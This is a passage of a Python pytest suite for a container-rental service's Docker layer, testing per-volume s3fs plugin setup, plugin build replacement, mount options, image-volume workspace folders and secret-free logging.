        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert not isinstance(result, FailedContainerRequest)
    assert ContainerWarningCode.ExternalVolumeFailed in (result.warnings or [])


@pytest.mark.asyncio
async def test_create_s3fs_volume_uses_a_plugin_instance_of_its_own(
    docker_service,
    monkeypatch,
):
    # DAH-2512: one shared plugin instance holds one credential pair and dies on
    # `plugin disable`, taking every other pod's mount on the host with it.
    ssh_client = RecordingSSHClient()
    stream_logs = AsyncMock(return_value=(True, ""))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    alias = "s3fs-celium-volume-safe"
    assert any(f"--alias {alias} " in command for command in ssh_client.commands)
    assert any(f"plugin set {alias} AWSACCESSKEYID=" in command for command in ssh_client.commands)
    assert any(f"plugin enable {alias}" in command for command in ssh_client.commands)
    assert f"volume create -d {alias} " in stream_logs.await_args.kwargs["command"]
    # the legacy instance is left alone entirely while the create succeeds
    assert not any(
        LEGACY_S3FS_PLUGIN_ALIAS == command.split()[-1] for command in ssh_client.commands
    )
    # the shared instance is only ever enabled, never reconfigured or disabled —
    # that is what used to break every other pod on the host
    forbidden = (
        f"/usr/bin/docker plugin disable {LEGACY_S3FS_PLUGIN_ALIAS} -f",
        f"/usr/bin/docker plugin set {LEGACY_S3FS_PLUGIN_ALIAS} ",
        f"/usr/bin/docker volume create -d {LEGACY_S3FS_PLUGIN_ALIAS} ",
    )
    assert not any(command.startswith(forbidden) for command in ssh_client.commands)


class InstallFailsSSHClient(RecordingSSHClient):
    def __init__(self, install_failures: int, install_stderr: str):
        super().__init__()
        self.install_failures = install_failures
        self.install_stderr = install_stderr

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        if "plugin install" in command and self.install_failures:
            self.install_failures -= 1
            return SimpleNamespace(stdout="", stderr=self.install_stderr, exit_status=1)
        return SimpleNamespace(stdout="", stderr="", exit_status=0)


def _s3fs_install_count(ssh_client) -> int:
    return sum("plugin install" in command for command in ssh_client.commands)


@pytest.mark.asyncio
@pytest.mark.parametrize(
    ("install_failures", "install_stderr", "expected_installs"),
    [
        # a Docker Hub TLS timeout on the plugin pull (node 72d90b60, 15 Nov) is tried again
        (1, 'failed to do request: Get "https://registry-1.docker.io/v2/": net/http: TLS handshake timeout', 2),
        # the retries stop after two
        (5, "net/http: TLS handshake timeout", 3),
        # an instance already installed for this volume is not pulled again
        (1, "Error response from daemon: plugin s3fs-celium-volume-safe:latest already exists", 1),
    ],
)
async def test_create_s3fs_volume_retries_a_failed_plugin_install(
    docker_service,
    monkeypatch,
    install_failures,
    install_stderr,
    expected_installs,
):
    ssh_client = InstallFailsSSHClient(install_failures, install_stderr)
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))
    monkeypatch.setattr(docker_service_module, "S3FS_PLUGIN_INSTALL_RETRY_WAIT_SECONDS", 0)

    result = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert result == (True, "")
    assert _s3fs_install_count(ssh_client) == expected_installs
    # the instance is still configured and enabled after the retried install
    assert any("plugin enable s3fs-celium-volume-safe" in command for command in ssh_client.commands)


class InstalledPluginSSHClient(RecordingSSHClient):
    # answers `plugin inspect` with the installed instance's reference, `docker ps` with the containers holding the
    # volume, `plugin rm` with plugin_rm_exit, every other command with `stdout`
    # `disabled`: the instance was left disabled, so `volume rm` fails (and the volume keeps it in use) until enabled
    def __init__(self, reference: str, stdout: str = "", plugin_rm_exit: int = 0, holders: str = "", disabled=False):
        super().__init__(stdout=stdout)
        self.reference = reference
        self.plugin_rm_exit = plugin_rm_exit
        self.holders = holders
        self.disabled = disabled

    async def run(self, command, *args, **kwargs):
        self.commands.append(command)
        if "plugin inspect --format '{{.PluginReference}}'" in command:
            return SimpleNamespace(stdout=self.reference + "\n", stderr="", exit_status=0)
        if command.startswith("/usr/bin/docker ps -aq --filter volume="):
            return SimpleNamespace(stdout=self.holders, stderr="", exit_status=0)
        if command.startswith("/usr/bin/docker plugin enable "):
            self.disabled = False
        if command.startswith("/usr/bin/docker volume rm ") and self.disabled:
            self.plugin_rm_exit = 1
            return SimpleNamespace(stdout="", stderr="driver s3fs-celium-volume-safe is disabled", exit_status=1)
        if command.startswith("/usr/bin/docker plugin rm "):
            stderr = "plugin s3fs-celium-volume-safe is in use" if self.plugin_rm_exit else ""
            return SimpleNamespace(stdout="", stderr=stderr, exit_status=self.plugin_rm_exit)
        return SimpleNamespace(stdout=self.stdout, stderr="", exit_status=0)


@pytest.mark.parametrize(
    ("reference", "current"),
    [
        # the mochoa build (s3fs 1.86: retries go out unsigned)
        ("docker.io/mochoa/s3fs-volume-plugin:latest", False),
        (f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", True),
        # `docker plugin create` records the name without the registry
        (docker_service_module.S3FS_PLUGIN_IMAGE, True),
        (f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}-old", False),
    ],
)
def test_only_our_plugin_build_counts_as_current(reference, current):
    plugin_image = docker_service_module.S3FS_PLUGIN_IMAGE
    assert docker_service_module._s3fs_plugin_is_current(reference, plugin_image) is current


@pytest.mark.asyncio
async def test_a_cpu_read_that_times_out_still_mounts_the_x86_plugin(docker_service, monkeypatch):
    ssh_client = InstalledPluginSSHClient("")
    monkeypatch.setattr(docker_service_module, "_run_with_host_timeout", AsyncMock(side_effect=TimeoutError))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is True, message
    installs = [command for command in ssh_client.commands if "plugin install" in command]
    assert len(installs) == 1
    assert f"plugin install {docker_service_module.S3FS_PLUGIN_IMAGE} " in installs[0]


@pytest.mark.asyncio
async def test_an_arm_node_gets_the_arm_plugin_and_loses_the_x86_one(docker_service, monkeypatch):
    # prod 18-22 Dec 2026: the x86 plugin installed on GB10 nodes but never started, so no Volume could be mounted
    ssh_client = InstalledPluginSSHClient(f"docker.io/{docker_service_module.S3FS_PLUGIN_IMAGE}", stdout="aarch64\n")
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is True, message
    # the host ends the CPU read itself, so a stalled one cannot hold the rent
    assert ssh_client.commands[0] == "timeout -k 5 10 sh -c 'uname -m'"
    removal = ssh_client.commands.index("/usr/bin/docker plugin rm s3fs-celium-volume-safe")
    installs = [i for i, command in enumerate(ssh_client.commands) if "plugin install" in command]
    assert len(installs) == 1 and installs[0] > removal
    assert f"plugin install {docker_service_module.S3FS_PLUGIN_IMAGE}-arm64 " in ssh_client.commands[installs[0]]


@pytest.mark.asyncio
@pytest.mark.parametrize("removed", [True, False], ids=["removed", "removal_fails"])
async def test_an_instance_of_another_build_is_removed_with_its_volume_or_the_rental_fails(
    docker_service, monkeypatch, removed
):
    # review on #2397: `plugin rm` failed while the old volume kept the instance in use, the install accepted
    # "already exists", and the rental ran on the old build
    ssh_client = InstalledPluginSSHClient("docker.io/mochoa/s3fs-volume-plugin:latest", plugin_rm_exit=0 if removed else 1)
    stream_logs = AsyncMock(return_value=(True, ""))
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    # no container references the volume; its handle goes first, then the instance it held in use
    assert ssh_client.commands[2:7] == [
        "/usr/bin/docker ps -aq --filter volume=celium-volume-safe",
        "/usr/bin/docker plugin enable s3fs-celium-volume-safe",
        "/usr/bin/docker volume rm celium-volume-safe",
        "/usr/bin/docker plugin disable s3fs-celium-volume-safe -f",
        "/usr/bin/docker plugin rm s3fs-celium-volume-safe",
    ]
    installed = any("plugin install" in command for command in ssh_client.commands)
    if removed:
        assert is_success is True and installed
    else:
        assert is_success is False and "could not be removed" in message and "in use" in message
        assert not installed
        stream_logs.assert_not_awaited()


@pytest.mark.asyncio
async def test_an_instance_of_another_build_left_disabled_is_still_replaced(docker_service, monkeypatch):
    # review on #2397: the old instance was force-disabled with its volume kept; Docker refused `volume rm` on the
    # disabled driver, so `plugin rm` failed and the rental stopped before the install
    ssh_client = InstalledPluginSSHClient("docker.io/mochoa/s3fs-volume-plugin:latest", disabled=True)
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, message = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is True, message
    assert any("plugin install" in command for command in ssh_client.commands)


@pytest.mark.asyncio
async def test_an_instance_of_another_build_stays_while_a_container_references_its_volume(docker_service, monkeypatch):
    # review on #2397: an edit/reboot parks the pod's stopped container, which keeps the volume; `plugin rm` then
    # failed after `disable -f` and the pod came back without its Volume
    ssh_client = InstalledPluginSSHClient("docker.io/mochoa/s3fs-volume-plugin:latest", holders="0123456789ab\n")
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=_s3fs_volume_info(),
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is True
    assert "/usr/bin/docker volume rm celium-volume-safe" not in ssh_client.commands
    assert "/usr/bin/docker plugin rm s3fs-celium-volume-safe" not in ssh_client.commands
    # the instance is only reconfigured and comes back enabled, as for one of our build
    assert ssh_client.commands[-1] == "/usr/bin/docker plugin enable s3fs-celium-volume-safe"


@pytest.mark.asyncio
async def test_create_s3fs_volume_frees_a_name_held_by_the_legacy_instance(
    docker_service,
    monkeypatch,
):
    # Hosts provisioned before DAH-2512 still hold the volume name under the shared
    # instance, and docker cannot even drop that handle while it is disabled.
    ssh_client = RecordingSSHClient()
    stream_logs = AsyncMock(side_effect=[(False, "volume name must be unique"), (True, "")])
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", stream_logs)
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is True
    assert stream_logs.await_count == 2
    assert ssh_client.commands.index(
        f"/usr/bin/docker plugin enable {LEGACY_S3FS_PLUGIN_ALIAS}"
    ) < ssh_client.commands.index(f"/usr/bin/docker volume rm {volume_info.name}")


@pytest.mark.asyncio
async def test_create_s3fs_volume_refuses_an_unsafe_volume_name(
    docker_service,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    volume_info = ExternalVolumeInfo(
        name=HOSTILE_VOLUME_NAME,
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
    )

    is_success, _ = await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=None,
    )

    assert is_success is False
    assert ssh_client.commands == []


@pytest.mark.asyncio
async def test_the_cache_disk_is_set_up_between_disable_and_enable(docker_service, monkeypatch):
    # DAH-7320: disable drops the instance's mounts and enable takes the ones that are there
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, "")))

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client, log_extra={}, volume_info=_s3fs_volume_info(), log_tag="tag", sysbox_subuid_base=None
    )

    alias = "s3fs-celium-volume-safe"
    order = [f"docker plugin disable {alias} -f", "s3fs_cache_ready", f"docker plugin enable {alias}"]
    positions = [next(i for i, c in enumerate(ssh_client.commands) if step in c) for step in order]
    assert positions == sorted(positions)
    # the cache options are the plugin's own (s3fs_volume_plugin/s3fs): in the mount options a Docker restart would
    # bring the cache back on the node's disk
    assert not any("use_cache" in command for command in ssh_client.commands)


@pytest.mark.asyncio
async def test_remove_s3fs_volume_plugin_removes_only_its_own_instance(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    await docker_service.remove_s3fs_volume_plugin(
        ssh_client=ssh_client, volume_name="celium-volume-safe"
    )

    assert ssh_client.commands == [
        "/usr/bin/docker plugin disable s3fs-celium-volume-safe -f",
        "/usr/bin/docker plugin rm s3fs-celium-volume-safe",
    ]


def test_only_v2_is_installed_or_enabled_and_only_s3fs_instances_are_disabled_removed_or_reconfigured():
    # disable, rm, set or upgrade on a loopback plugin loses every volume whose backing file is in its rootfs
    source = open(docker_service_module.__file__).read()

    targets = re.findall(r"""docker plugin (?:disable|rm|remove|set|upgrade|push|create) ([^\s"']+)""", source)

    assert set(targets) == {"{plugin_alias}"}
    installed_or_enabled = re.findall(r"""docker plugin (?:install|enable) ([^\s"']+)""", source)
    assert set(installed_or_enabled) == {
        "{plugin_image}",
        "{plugin_alias}",
        "{LEGACY_S3FS_PLUGIN_ALIAS}",
    }
    images = re.findall(r"\bplugin_image = (.+)", source)
    assert images == ["S3FS_PLUGIN_IMAGE_ARM64 if is_arm else S3FS_PLUGIN_IMAGE"]
    assert set(re.findall(r"\bplugin_alias(?:: str)? = (\w+)", source)) == {"_s3fs_plugin_alias"}


@pytest.mark.parametrize("volume_name", ["vloopback", "vloopback-v2", "volume_abc"])
def test_s3fs_plugin_alias_never_names_a_loopback_plugin(volume_name):
    assert not _is_vloopback_driver(_s3fs_plugin_alias(volume_name))


@pytest.mark.asyncio
async def test_remove_s3fs_volume_plugin_ignores_unsafe_volume_name(
    docker_service,
):
    ssh_client = RecordingSSHClient()

    await docker_service.remove_s3fs_volume_plugin(
        ssh_client=ssh_client, volume_name=HOSTILE_VOLUME_NAME
    )

    assert ssh_client.commands == []


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "sysbox_subuid_base,store,expected_options",
    [
        # Sysbox cannot ID-shift a FUSE mount, so s3fs must report the objects as
        # owned by the host uid sysbox maps container root to.
        (231072, {}, "allow_other,umask=0000,uid=231072,gid=231072"),
        (None, {}, "allow_other,umask=0000"),
        # a store other than AWS: without url= s3fs would look for the bucket on AWS
        (
            231072,
            {"endpoint": "https://s3.hippius.com", "region": "decentralized"},
            "allow_other,umask=0000,uid=231072,gid=231072,url=https://s3.hippius.com,use_path_request_style,sigv4,"
            "endpoint=decentralized,parallel_count=32,multipart_size=64",
        ),
    ],
)
async def test_create_s3fs_volume_mount_options(
    docker_service,
    monkeypatch,
    sysbox_subuid_base,
    store,
    expected_options,
):
    ssh_client = RecordingSSHClient()
    monkeypatch.setattr(
        docker_service, "execute_and_stream_logs", AsyncMock(return_value=(True, ""))
    )
    volume_info = ExternalVolumeInfo(
        name="celium-volume-safe",
        plugin="s3fs",
        iam_user_access_key="access-key",
        iam_user_secret_key="secret-key",
        **store,
    )

    await docker_service.create_s3fs_volume(
        ssh_client=ssh_client,
        log_extra={},
        volume_info=volume_info,
        log_tag="tag",
        sysbox_subuid_base=sysbox_subuid_base,
    )

    assert any(
        shlex.quote(f"DEFAULT_S3FSOPTS={expected_options}") in command
        for command in ssh_client.commands
    )


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "subuid_file,expected_base",
    [
        ("ubuntu:100000:65536\nsysbox:231072:65536", 231072),
        ("sysbox:231072:1048576", None),
        ("liumuser:100000:65536", None),
        ("", None),
        ("sysbox:not-a-number:65536", None),
    ],
)
async def test_resolve_sysbox_subuid_base(docker_service, subuid_file, expected_base):
    ssh_client = RecordingSSHClient(stdout=subuid_file)

    base = await docker_service.resolve_sysbox_subuid_base(
        ssh_client=ssh_client, log_extra={}
    )

    assert base == expected_base
    # Must read the HOST's file: the ssh session lands inside the executor
    # container, whose own /etc/subuid carries no sysbox entry.
    assert ssh_client.commands == ["cat /proc/1/root/etc/subuid"]


@pytest.mark.asyncio
async def test_create_container_streams_sdk_run_error_details(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    docker_service.rental_docker_client_factory.client.run_container_error = (
        RentalDockerOperationError(
            "Docker SDK run container failed: VolumeDriver.Mount: "
            "error mounting celium-volume-test: Software caused connection abort; "
            "fstype should be s3fs"
        )
    )
    payload = _base_create_payload()

    result = await docker_service.create_container(
        payload=payload,
        executor_info=executor_info,
        keypair=keypair,
        private_key="encrypted-private-key",
    )

    assert isinstance(result, FailedContainerRequest)
    assert result.failure_step == "docker_run"
    streamed_messages = [
        call.args[0] for call in docker_service.stream_log.await_args_list
    ]
    assert "Creating docker container" in streamed_messages
    assert any("VolumeDriver.Mount" in message for message in streamed_messages)
    assert any("fstype should be s3fs" in message for message in streamed_messages)


@pytest.mark.asyncio
@pytest.mark.parametrize("still_uncovered", [False, True])
async def test_create_container_puts_the_images_own_volumes_into_the_pods_volume(
    docker_service, executor_info, keypair, monkeypatch, still_uncovered
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    client = docker_service.rental_docker_client_factory.client
    run_container = client.run_container

    async def refuse_uncovered_volumes(spec):
        await run_container(spec)
        if still_uncovered or len(client.run_specs) == 1:
            raise UncoveredImageVolumes(["/a b", "/a b/c"])

    monkeypatch.setattr(client, "run_container", refuse_uncovered_volumes)
    payload = _base_create_payload()

    result = await docker_service.create_container(
        payload=payload, executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
    )

    first, second = client.run_specs  # a second refusal ends the create
    workspace = first.volumes[0].source
    assert second.volumes == (
        *first.volumes,
        VolumeMount(workspace, "/a b", subpath=".lium-image-volumes/%2Fa%20b"),
        VolumeMount(workspace, "/a b/c", subpath=".lium-image-volumes/%2Fa%20b%2Fc"),
    )
    (made,) = [command for command in ssh_client.commands if ".lium-image-volumes" in command]
    assert f"-v {workspace}:/v " in made
    assert "mkdir -p .lium-image-volumes/%2Fa%20b .lium-image-volumes/%2Fa%20b%2Fc" in made
    assert client.removed_containers[0]["remove_volumes"] is True
    assert isinstance(result, FailedContainerRequest) is still_uncovered


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "error, container_id, other_create, emptied",
    [
        ("failed to populate volume: write /big/f4: no space left on device", None, False, True),
        ("no space left on device", None, True, False),  # the files can be the other create's
        ("no space left on device", "created-id", False, False),
        ("server error", None, False, False),
    ],
)
async def test_a_copy_cut_off_by_a_full_workspace_is_taken_out_of_the_folders_that_were_empty(
    docker_service, executor_info, keypair, monkeypatch, error, container_id, other_create, emptied
):
    class Helper(RecordingSSHClient):
        async def run(self, command, *args, **kwargs):
            result = await super().run(command, *args, **kwargs)
            if "mkdir -p .lium-image-volumes" in command:
                return SimpleNamespace(exit_status=0, stdout=".lium-image-volumes/%2Fbig\n", stderr="")
            return result

    ssh_client = Helper()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    failed = RentalDockerOperationError(error)
    if container_id:
        failed.container_id = container_id
    docker_service.rental_docker_client_factory.client.run_container = AsyncMock(
        side_effect=[UncoveredImageVolumes(["/big", "/kept"]), failed]
    )

    monkeypatch.setattr(docker_service_module.inflight_creates, "is_only_create", lambda *_: not other_create)

    result = await docker_service.create_container(
        payload=_base_create_payload(), executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
    )

    assert isinstance(result, FailedContainerRequest)
    commands = [command for command in ssh_client.commands if "-mindepth 1 -delete" in command]
    assert len(commands) == emptied
    assert all(" ps -q --filter volume=" in command.split(" run --rm ")[0] for command in commands)
    emptying = "'find .lium-image-volumes/%2Fbig -mindepth 1 -delete && touch .lium-image-volumes/%2Fbig@'"
    assert all(command.endswith(emptying) for command in commands)


@pytest.mark.parametrize(
    "files, printed, left",
    [
        # what an emptied workspace keeps: the directories a nested path is mounted on. Our folders stay (a parked pod's)
        (["%2Fd/a/b/"], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"]),
        # an empty directory of the renter's own is theirs
        (["%2Fd/a/b/", "%2Fd/logs/"], ["%2Fd%2Fa%2Fb"], ["%2Fd", "%2Fd/a", "%2Fd/a/b", "%2Fd/logs", "%2Fd%2Fa%2Fb"]),
        (
            ["%2Fd/a/b/", "mine-empty/"],
            ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"],
            ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb", "mine-empty"],
        ),
        ([], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"]),
        # only this image's marks are named: another one can be a file of the renter's, or another image's
        (["%2Fd@", "%2Fe@"], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb"], ["%2Fd", "%2Fd@", "%2Fd%2Fa%2Fb", "%2Fe@"]),
        # only the outer path was emptied: the nested path still has its own folder, so /d stays as the renter left it
        (["%2Fd/a/b/", "%2Fd%2Fa%2Fb/"], ["%2Fd%2Fa%2Fb"], ["%2Fd", "%2Fd/a", "%2Fd/a/b", "%2Fd%2Fa%2Fb"]),
    ],
)
def test_the_volume_folders_script_empties_only_what_docker_left(tmp_path, files, printed, left):
    ours = tmp_path / ".lium-image-volumes"
    for name in files:
        path = ours / name
        (path if name.endswith("/") else path.parent).mkdir(parents=True, exist_ok=True)
        if not name.endswith("/"):
            path.write_text("mine")
    folders = {path: f".lium-image-volumes/{path.replace('/', '%2F')}" for path in ("/d", "/d/a/b")}

    done = subprocess.run(
        ["sh", "-c", docker_service_module._image_volume_folders_script(folders)],
        cwd=tmp_path, capture_output=True, text=True, check=True,
    )

    assert [line.removeprefix(".lium-image-volumes/") for line in done.stdout.splitlines()] == printed
    assert sorted(str(path.relative_to(ours)) for path in ours.rglob("*")) == sorted(left)


@pytest.mark.parametrize(
    "path, whole_workspace, refilled",
    [("/d", True, True), ("/d", False, False), ("/" + "d" * 246, True, True)],  # the last: folder names of 249 and 255
)
def test_an_emptied_workspace_gets_the_image_files_after_the_container_was_started_again(
    tmp_path, path, whole_workspace, refilled
):
    folders = {name: f".lium-image-volumes/{name.replace('/', '%2F')}" for name in (path, f"{path}/sub")}
    outer, inner = (tmp_path / folder for folder in folders.values())

    def run(**kwargs):
        script = docker_service_module._image_volume_folders_script(folders, **kwargs)
        done = subprocess.run(["sh", "-c", script], cwd=tmp_path, capture_output=True, text=True, check=True)
        return folders[path] in done.stdout.splitlines()

    (outer / "sub").mkdir(parents=True)  # what is left: the directory Docker mounts the nested path on
    if not whole_workspace:
        inner.mkdir()
    for _ in range(2):  # a second stop and start changes nothing
        run(for_start=True)
        assert (outer / "sub").is_dir() and inner.is_dir()

    for _ in range(2):  # Docker copies the image's files into an empty folder; a create that fails before keeps the mark
        assert run() is refilled
        (outer / "sub").mkdir(exist_ok=True)  # the previous container's start
    outer.with_name(outer.name + "@").unlink(missing_ok=True)  # the create has filled the folder
    assert run() is False  # the renter emptied only the outer path afterwards: it stays as left
    assert sorted(folder.name for folder in outer.parent.iterdir()) == [outer.name, inner.name]


@pytest.mark.asyncio
@pytest.mark.parametrize(
    "error, container_id, removed", [(None, None, True), ("server error", None, False), ("start failed", "created-id", True)]
)
async def test_a_mark_goes_only_once_the_container_is_created(
    docker_service, executor_info, keypair, monkeypatch, error, container_id, removed
):
    class Helper(RecordingSSHClient):
        async def run(self, command, *args, **kwargs):
            result = await super().run(command, *args, **kwargs)
            if "mkdir -p .lium-image-volumes" in command:
                return SimpleNamespace(exit_status=0, stdout=".lium-image-volumes/%2Fd@\n", stderr="")
            return result

    ssh_client = Helper()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    failed = RentalDockerOperationError(error)
    if container_id:
        failed.container_id = container_id
    docker_service.rental_docker_client_factory.client.run_container = AsyncMock(
        side_effect=[UncoveredImageVolumes(["/d", "/d/sub"]), failed if error else "cid"]
    )

    result = await docker_service.create_container(
        payload=_base_create_payload(), executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
    )

    assert isinstance(result, FailedContainerRequest) is bool(error)
    marks = [command for command in ssh_client.commands if command.endswith(" rm -f .lium-image-volumes/%2Fd@")]
    assert len(marks) == removed


@pytest.mark.asyncio
@pytest.mark.parametrize("exit_status, repaired", [(0, "volume_x"), (3, None)])
async def test_the_folders_a_stopped_container_mounts_are_made_again(docker_service, exit_status, repaired):
    folder = ".lium-image-volumes/%2Fa%20b"
    mounts = [
        {"Type": "volume", "Source": "volume_x", "Target": "/a b", "VolumeOptions": {"Subpath": folder}},
        {"Type": "volume", "Source": "other", "Target": "/c", "VolumeOptions": {"Subpath": "theirs"}},
        {"Type": "volume", "Target": "/var/lib/docker", "VolumeOptions": {"DriverConfig": {"Name": "vloopback"}}},
    ]
    commands = []

    async def run(command, **kwargs):
        commands.append(command)
        if ".HostConfig.Mounts" in command:
            return SimpleNamespace(exit_status=0, stdout=json.dumps(mounts), stderr="")
        return SimpleNamespace(exit_status=exit_status if "mkdir -p" in command else 0, stdout="", stderr="")

    ssh_client = SimpleNamespace(run=run)

    assert await docker_service._repair_stale_mountpoint_of_container_volume(ssh_client, "cid", {}) == repaired
    (made,) = [command for command in commands if "mkdir -p" in command]
    assert "-v volume_x:/v " in made and f"mkdir -p {folder} || exit 1" in made


@pytest.mark.asyncio
async def test_a_delete_while_the_image_volume_folders_are_made_ends_the_create(
    docker_service, executor_info, keypair, monkeypatch
):
    # a second `containers/create` would make the deleted pod's workspace volume anew
    payload = _base_create_payload()
    executor = docker_service_module.executor_key(payload)

    class DeleteDuringTheHelper(RecordingSSHClient):
        async def run(self, command, *args, **kwargs):
            if ".lium-image-volumes" in command:
                docker_service_module.inflight_creates.cancel(payload.pod_id, executor)
            return await super().run(command, *args, **kwargs)

    _patch_create_harness(monkeypatch, docker_service, DeleteDuringTheHelper())
    created = []

    async def run_container(spec):
        spec.before_create()  # as the SDK, right before `containers/create`
        created.append(spec)
        raise UncoveredImageVolumes(["/data"])

    monkeypatch.setattr(docker_service.rental_docker_client_factory.client, "run_container", run_container)

    with docker_service_module.inflight_creates.track(payload.pod_id, executor):
        result = await docker_service.create_container(
            payload=payload, executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
        )

    assert isinstance(result, FailedContainerRequest) and result.failure_step == "cancelled_by_delete"
    assert len(created) == 1


@pytest.mark.asyncio
@pytest.mark.parametrize("refused_removals", [1, 2])
async def test_a_first_container_docker_does_not_remove_is_removed_by_its_own_id(
    docker_service, executor_info, keypair, monkeypatch, refused_removals
):
    # it still holds the pod's name, so the second run meets it: never kept as another create's container
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    client = docker_service.rental_docker_client_factory.client
    payload = _base_create_payload()
    uncovered = UncoveredImageVolumes(["/data"])
    uncovered.container_id = "first-id"
    conflict = Exception(f'409 Conflict. The container name "/pod_{payload.pod_id}" is already in use by container "x"')
    client.run_container = AsyncMock(side_effect=[uncovered, conflict, "second-id"])
    busy = Exception("driver failed to remove root filesystem: device or resource busy")
    client.remove_container = AsyncMock(side_effect=[busy] * refused_removals + [None])

    with docker_service_module.inflight_creates.track(payload.pod_id, docker_service_module.executor_key(payload)):
        result = await docker_service.create_container(
            payload=payload, executor_info=executor_info, keypair=keypair, private_key="encrypted-private-key"
        )

    assert [call.kwargs["container_name"] for call in client.remove_container.await_args_list] == ["first-id"] * 2
    failed = refused_removals == 2
    assert isinstance(result, FailedContainerRequest) is failed
    assert any("docker rm -fv first-id" in command for command in ssh_client.commands) is failed
    assert any(f"docker volume rm volume_{payload.pod_id}" in command for command in ssh_client.commands) is failed


@pytest.mark.asyncio
async def test_create_container_emits_secret_safe_sdk_operation_logs(
    docker_service,
    executor_info,
    keypair,
    monkeypatch,
    caplog,
):
    ssh_client = RecordingSSHClient()
    _patch_create_harness(monkeypatch, docker_service, ssh_client)
    payload = _base_create_payload(docker_image=HOSTILE_IMAGE)

    with caplog.at_level(logging.INFO):
        await docker_service.create_container(
            payload=payload,
            executor_info=executor_info,
            keypair=keypair,
            private_key="encrypted-private-key",
        )

    sdk_extras = _sdk_log_extras(caplog)
    succeeded_operations = {
        extra["docker_operation"]
        for extra in sdk_extras
        if extra["operation_status"] == "succeeded"
    }

    assert {
        "login",
        "pull",
        "run_container",
        "exec_create_ssh_bootstrap_script",
        "exec_run_ssh_bootstrap_script",
        "exec_add_authorized_keys",
        "exec_append_environment",
    }.issubset(succeeded_operations)

    run_extra = _sdk_log_extra(
        caplog,
        operation="run_container",
        status="succeeded",
    )
    assert run_extra["host_shell_command"] is False
    assert run_extra["container_name"] == "pod_00000000-0000-0000-0000-0000000000aa"
    assert run_extra["pod_id"] == payload.pod_id
    assert run_extra["image"] == HOSTILE_IMAGE
    assert run_extra["command_argc"] == 2
    assert "Jtd7" not in str(sdk_extras)
    assert sorted(run_extra["environment_keys"]) == [
        "APP_MODE",
